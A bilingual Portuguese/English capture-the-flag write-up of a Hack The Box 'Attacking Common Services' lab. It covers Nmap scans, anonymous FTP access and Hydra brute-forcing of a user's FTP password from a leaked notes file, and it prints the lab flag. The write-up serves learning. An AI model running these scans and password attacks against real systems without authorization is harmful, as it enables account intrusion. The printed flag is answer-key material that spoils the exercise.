# Hack The Box — Attacking Common Services - Medium

![Hack The Box](https://img.shields.io/badge/Platform-Hack%20The%20Box-9FEF00?style=for-the-badge&logo=hackthebox&logoColor=black)
![Difficulty](https://img.shields.io/badge/Difficulty-Medium-orange?style=for-the-badge)
![OS](https://img.shields.io/badge/OS-Linux-blue?style=for-the-badge)

---

# 🇧🇷 Português

## 1. Sobre o laboratório

| Informação | Detalhes |
|---|---|
| Plataforma | Hack The Box |
| Módulo | Attacking Common Services - Medium |
| Alvo | InlaneFreight |
| Endereço IP | `10.129.201.127` |
| Sistema operacional | Linux |
| Dificuldade | Medium |

### Objetivo

Neste laboratório, investiguei serviços comuns expostos em um servidor Linux, com foco em reconhecimento, enumeração de serviços FTP e identificação de credenciais.

O exercício mostrou como um acesso anônimo aparentemente limitado pode fornecer informações suficientes para avançar na exploração. A partir de um arquivo encontrado em um servidor FTP, consegui identificar uma possível lista de senhas, testar as combinações com Hydra e autenticar como o usuário `simon` em outro serviço FTP.

## 2. Reconhecimento inicial

Comecei verificando a conectividade com o alvo:

```bash
ping 10.129.201.127
```

O servidor respondeu ao teste ICMP, embora tenha apresentado 50% de perda de pacotes durante a tentativa.

Em seguida, configurei a resolução do domínio no arquivo `/etc/hosts`:

```bash
sudo nano /etc/hosts
```

Adicionei a seguinte entrada:

```text
10.129.201.127 inlanefreight.htb
```

### 2.1. Identificação de serviços com Nmap

Com a resolução configurada, iniciei a enumeração:

```bash
nmap -sSCV -T4 inlanefreight.htb
```

A varredura identificou os seguintes serviços:

| Porta | Serviço | Versão / Informação |
|---|---|---|
| 22 | SSH | OpenSSH 8.2p1 Ubuntu |
| 53 | DNS | ISC BIND 9.16.1 |
| 110 | POP3 | Dovecot pop3d |
| 995 | POP3S | Dovecot pop3d com SSL |
| 2121 | FTP | ProFTPD |

Também identifiquei que o ambiente utilizava Linux Ubuntu, informação confirmada pela detecção de serviços e pelo certificado apresentado pelo POP3.

### 2.2. Enumeração completa de portas

Para verificar se existiam serviços adicionais em portas menos convencionais, executei uma varredura completa de portas TCP:

```bash
nmap -sS -T4 -p- inlanefreight.htb -v
```

A varredura demorou aproximadamente 13 minutos e revelou uma porta adicional:

```text
30021/tcp open
```

Com isso, identifiquei dois serviços FTP no mesmo host: um na porta `2121` e outro na porta `30021`.

Para identificar melhor o serviço da nova porta, executei:

```bash
nmap -sSCV -T4 -p30021 inlanefreight.htb
```

Resultado:

```text
30021/tcp open ftp ProFTPD
```

Essa descoberta mudou a direção da investigação, pois passei a analisar os dois serviços FTP separadamente.

## 3. Investigação do serviço FTP na porta 30021

Decidi verificar se o FTP na porta `30021` permitia autenticação anônima:

```bash
ftp inlanefreight.htb 30021
```

Quando solicitado, utilizei o usuário:

```text
anonymous
```

O servidor aceitou o acesso:

```text
331 Anonymous login ok, send your complete email address as your password
230 Anonymous access granted, restrictions apply
```

### 3.1. Enumeração de diretórios

Após a autenticação, listei o conteúdo disponível:

```ftp
ls
```

Encontrei o diretório:

```text
simon
```

Acessei o diretório e verifiquei seu conteúdo:

```ftp
cd simon
ls
```

O arquivo encontrado foi:

```text
mynotes.txt
```

### 3.2. Download e análise de mynotes.txt

Realizei o download do arquivo:

```ftp
get mynotes.txt
```

Depois de encerrar a conexão FTP, consultei seu conteúdo:

```bash
cat mynotes.txt
```

O arquivo continha diversos valores que aparentavam ser possíveis senhas:

```text
234987123948729384293
+23358093845098
ThatsMyBigDog
Rock!ng#May
Puuuuuh7823328
[REDACTED]
237oHs71ohls18H127!!9skaP
238u1xjn1923nZGSb261Bs81
```

A presença desse arquivo chamou minha atenção. Como estava dentro de um diretório chamado `simon`, considerei a possibilidade de que algumas dessas combinações pertencessem ao usuário.

Em vez de descartar o conteúdo, decidi utilizá-lo como uma wordlist para testar o acesso aos serviços FTP disponíveis.

## 4. Testes de credenciais com Hydra

Inicialmente, tive alguns problemas com a sintaxe do Hydra ao tentar especificar a porta do serviço.

As primeiras tentativas foram:

```bash
hydra -l simon -P mynotes.txt ftp 10.129.201.127:30021
```

```bash
hydra -l simon -P mynotes.txt ftp 10.129.201.127 30021
```

Ambas retornaram o erro:

```text
[ERROR] Unknown service
```

Após ajustar a ordem dos parâmetros, consegui executar a ferramenta corretamente.

### 4.1. Teste na porta 30021

```bash
hydra -l simon -P mynotes.txt -s 30021 10.129.201.127 ftp
```

O teste não encontrou nenhuma senha válida nessa porta.

### 4.2. Teste na porta 2121

Em seguida, direcionei os testes para o outro serviço FTP:

```bash
hydra -l simon -P mynotes.txt -s 2121 10.129.201.127 ftp
```

Dessa vez, o Hydra encontrou uma combinação válida:

```text
[2121][ftp] host: 10.129.201.127
login: simon
password: [REDACTED]
```

Esse resultado confirmou que uma das senhas presentes no arquivo `mynotes.txt` permitia autenticação como `simon` no serviço FTP da porta `2121`.

## 5. Acesso autenticado ao FTP

Com a credencial identificada, conectei-me ao serviço FTP utilizando o usuário `simon`:

```bash
ftp simon@inlanefreight.htb 2121
```

O servidor confirmou a autenticação:

```text
220 ProFTPD Server (InlaneFTP)
331 Password required for simon
230 User simon logged in
```

Após entrar, listei os arquivos disponíveis:

```ftp
ls
```

O resultado apresentou dois itens:

```text
-rw-r--r--   1 root   root    29 Apr 20 2022 flag.txt
drwxrwxr-x   3 simon  simon  4096 Apr 18 2022 Maildir
```

O arquivo `flag.txt` indicava que eu poderia estar próximo de concluir o objetivo dessa etapa. Também identifiquei o diretório `Maildir`, associado ao usuário Simon.

### 5.1. Obtendo a flag

Realizei o download do arquivo:

```ftp
get flag.txt
```

Depois, encerrei a sessão e visualizei seu conteúdo localmente:

```bash
cat flag.txt
```

A flag recuperada foi:

```text
HTB{1qay2wsx3EDC4rfv_M3D1UM}
```

<badge color="success">Flag obtida</badge>

## 6. Conclusão e aprendizados

O ponto mais interessante dessa exploração foi perceber que o acesso anônimo ao primeiro serviço FTP não representava apenas uma oportunidade de leitura de arquivos. Ele também forneceu informações que permitiram avançar para outro serviço no mesmo servidor.

O arquivo `mynotes.txt` acabou sendo a peça-chave. Utilizando seu conteúdo como wordlist, consegui identificar uma senha válida para o usuário `simon` na porta `2121`.

Com a autenticação estabelecida, encontrei o arquivo `flag.txt` e concluí essa etapa do laboratório.

### Principais conhecimentos praticados

- Reconhecimento de hosts e serviços com Nmap.
- Enumeração completa de portas TCP.
- Identificação de serviços FTP em portas não convencionais.
- Investigação de autenticação anônima.
- Enumeração de diretórios e arquivos via FTP.
- Download e análise de arquivos remotos.
- Utilização de arquivos encontrados como wordlists.
- Testes de credenciais com Hydra.
- Configuração de portas específicas utilizando o parâmetro `-s`.
- Autenticação em serviços FTP com credenciais identificadas.

### Ferramentas utilizadas

| Ferramenta | Finalidade |
|---|---|
| Ping | Verificação de conectividade |
| Nmap | Reconhecimento e enumeração de portas |
| FTP | Acesso e transferência de arquivos |
| Hydra | Testes de credenciais |
| Nano | Edição do arquivo `/etc/hosts` |
| Cat | Leitura dos arquivos baixados |

### Resultado final

| Etapa | Resultado |
|---|---|
| Reconhecimento inicial | Concluído |
| Enumeração completa de portas | Concluída |
| Identificação dos serviços FTP | Concluída |
| Acesso anônimo na porta 30021 | Confirmado |
| Download de `mynotes.txt` | Concluído |
| Identificação da senha de Simon | Concluída |
| Acesso autenticado na porta 2121 | Confirmado |
| Download de `flag.txt` | Concluído |
| Flag | Obtida |

---

# 🇺🇸 English

## 1. Lab Overview

| Information | Details |
|---|---|
| Platform | Hack The Box |
| Module | Attacking Common Services - Medium |
| Target | InlaneFreight |
| IP Address | `10.129.201.127` |
| Operating System | Linux |
| Difficulty | Medium |

### Objective

In this lab, I investigated common services exposed on a Linux server, focusing on reconnaissance, FTP enumeration, and credential discovery.

The exercise showed how seemingly limited anonymous access can provide enough information to move forward during an assessment. By retrieving a file from an anonymous FTP server, I obtained a list of potential passwords, tested them with Hydra, and successfully authenticated as the `simon` user on another FTP service.

## 2. Initial Reconnaissance

I started by checking connectivity to the target:

```bash
ping 10.129.201.127
```

The server responded to ICMP requests, although the test showed 50% packet loss.

Next, I configured domain resolution in `/etc/hosts`:

```bash
sudo nano /etc/hosts
```

I added the following entry:

```text
10.129.201.127 inlanefreight.htb
```

### 2.1. Service Identification with Nmap

With domain resolution configured, I started the enumeration process:

```bash
nmap -sSCV -T4 inlanefreight.htb
```

The scan identified the following services:

| Port | Service | Version / Information |
|---|---|---|
| 22 | SSH | OpenSSH 8.2p1 Ubuntu |
| 53 | DNS | ISC BIND 9.16.1 |
| 110 | POP3 | Dovecot pop3d |
| 995 | POP3S | Dovecot pop3d with SSL |
| 2121 | FTP | ProFTPD |

The service detection and POP3 certificate also provided indications that the target was running an Ubuntu Linux environment.

### 2.2. Full Port Enumeration

To check for additional services running on less common ports, I performed a full TCP port scan:

```bash
nmap -sS -T4 -p- inlanefreight.htb -v
```

The scan took approximately 13 minutes and revealed an additional open port:

```text
30021/tcp open
```

This showed that two FTP services were running on the same host, one on port `2121` and another on port `30021`.

To identify the newly discovered service, I ran:

```bash
nmap -sSCV -T4 -p30021 inlanefreight.htb
```

The result identified:

```text
30021/tcp open ftp ProFTPD
```

This discovery changed the direction of my investigation, as I decided to examine both FTP services separately.

## 3. Investigating FTP on Port 30021

I decided to check whether the FTP service on port `30021` allowed anonymous authentication:

```bash
ftp inlanefreight.htb 30021
```

When prompted, I entered:

```text
anonymous
```

The server requested an email address as the password and granted access:

```text
331 Anonymous login ok, send your complete email address as your password
230 Anonymous access granted, restrictions apply
```

### 3.1. Directory Enumeration

After logging in, I listed the available content:

```ftp
ls
```

I found a directory named:

```text
simon
```

I entered the directory and checked its contents:

```ftp
cd simon
ls
```

The file I found was:

```text
mynotes.txt
```

### 3.2. Downloading and Analyzing mynotes.txt

I downloaded the file:

```ftp
get mynotes.txt
```

After closing the FTP connection, I inspected its contents:

```bash
cat mynotes.txt
```

The file contained several values that appeared to be potential passwords:

```text
234987123948729384293
+23358093845098
ThatsMyBigDog
Rock!ng#May
Puuuuuh7823328
[REDACTED]
237oHs71ohls18H127!!9skaP
238u1xjn1923nZGSb261Bs81
```

The file caught my attention. Since it was stored inside a directory named `simon`, I considered the possibility that some of these values could belong to that user.

Rather than ignoring the information, I decided to use it as a wordlist and test the available FTP services.

## 4. Credential Testing with Hydra

Initially, I ran into some syntax issues when trying to specify the FTP port in Hydra.

My first attempts were:

```bash
hydra -l simon -P mynotes.txt ftp 10.129.201.127:30021
```

```bash
hydra -l simon -P mynotes.txt ftp 10.129.201.127 30021
```

Both attempts returned:

```text
[ERROR] Unknown service
```

After adjusting the parameter order, I was able to execute the tool correctly.

### 4.1. Testing Port 30021

```bash
hydra -l simon -P mynotes.txt -s 30021 10.129.201.127 ftp
```

The test did not find a valid password on this port.

### 4.2. Testing Port 2121

Next, I redirected the test to the other FTP service:

```bash
hydra -l simon -P mynotes.txt -s 2121 10.129.201.127 ftp
```

This time, Hydra found a valid credential pair:

```text
[2121][ftp] host: 10.129.201.127
login: simon
password: [REDACTED]
```

This confirmed that one of the passwords found in `mynotes.txt` allowed authentication as `simon` on the FTP service running on port `2121`.

## 5. Authenticated FTP Access

With the discovered credentials, I connected to the FTP service using the `simon` account:

```bash
ftp simon@inlanefreight.htb 2121
```

The server confirmed successful authentication:

```text
220 ProFTPD Server (InlaneFTP)
331 Password required for simon
230 User simon logged in
```

Once connected, I listed the available files:

```ftp
ls
```

The output showed two entries:

```text
-rw-r--r--   1 root   root    29 Apr 20 2022 flag.txt
drwxrwxr-x   3 simon  simon  4096 Apr 18 2022 Maildir
```

The `flag.txt` file indicated that I might be close to completing this stage of the lab. I also noticed the `Maildir` directory, which was associated with the Simon user.

### 5.1. Retrieving the Flag

I downloaded the file:

```ftp
get flag.txt
```

After ending the session, I checked its contents locally:

```bash
cat flag.txt
```

The retrieved flag was:

```text
HTB{1qay2wsx3EDC4rfv_M3D1UM}
```

<badge color="success">Flag captured</badge>

## 6. Conclusion and Key Takeaways

The most interesting part of this assessment was realizing that anonymous access to the first FTP service was more than just an opportunity to read files. It also provided information that helped me move forward against another service running on the same server.

The `mynotes.txt` file turned out to be the key. By using its contents as a wordlist, I identified a valid password for the `simon` user on port `2121`.

With authenticated access established, I retrieved `flag.txt` and completed this stage of the lab.

### Skills Practiced

- Host and service reconnaissance with Nmap.
- Full TCP port enumeration.
- Identification of FTP services on non-standard ports.
- Investigation of anonymous authentication.
- FTP directory and file enumeration.
- Downloading and analyzing remote files.
- Using discovered files as password wordlists.
- Credential testing with Hydra.
- Specifying custom ports using the `-s` parameter.
- Authenticating to FTP services with discovered credentials.

### Tools Used

| Tool | Purpose |
|---|---|
| Ping | Connectivity testing |
| Nmap | Port and service reconnaissance |
| FTP | Remote access and file transfers |
| Hydra | Credential testing |
| Nano | Editing `/etc/hosts` |
| Cat | Reading downloaded files |

### Final Results

| Step | Result |
|---|---|
| Initial reconnaissance | Completed |
| Full port enumeration | Completed |
| FTP service identification | Completed |
| Anonymous access on port 30021 | Confirmed |
| `mynotes.txt` download | Completed |
| Simon's password discovery | Completed |
| Authenticated access on port 2121 | Confirmed |
| `flag.txt` download | Completed |
| Flag | Retrieved |

---

*Personal lab documentation for hands-on learning in Pentesting, Offensive Security, and Red Team operations.*

*Documentação pessoal de estudos práticos em Pentest, Offensive Security e operações de Red Team.*
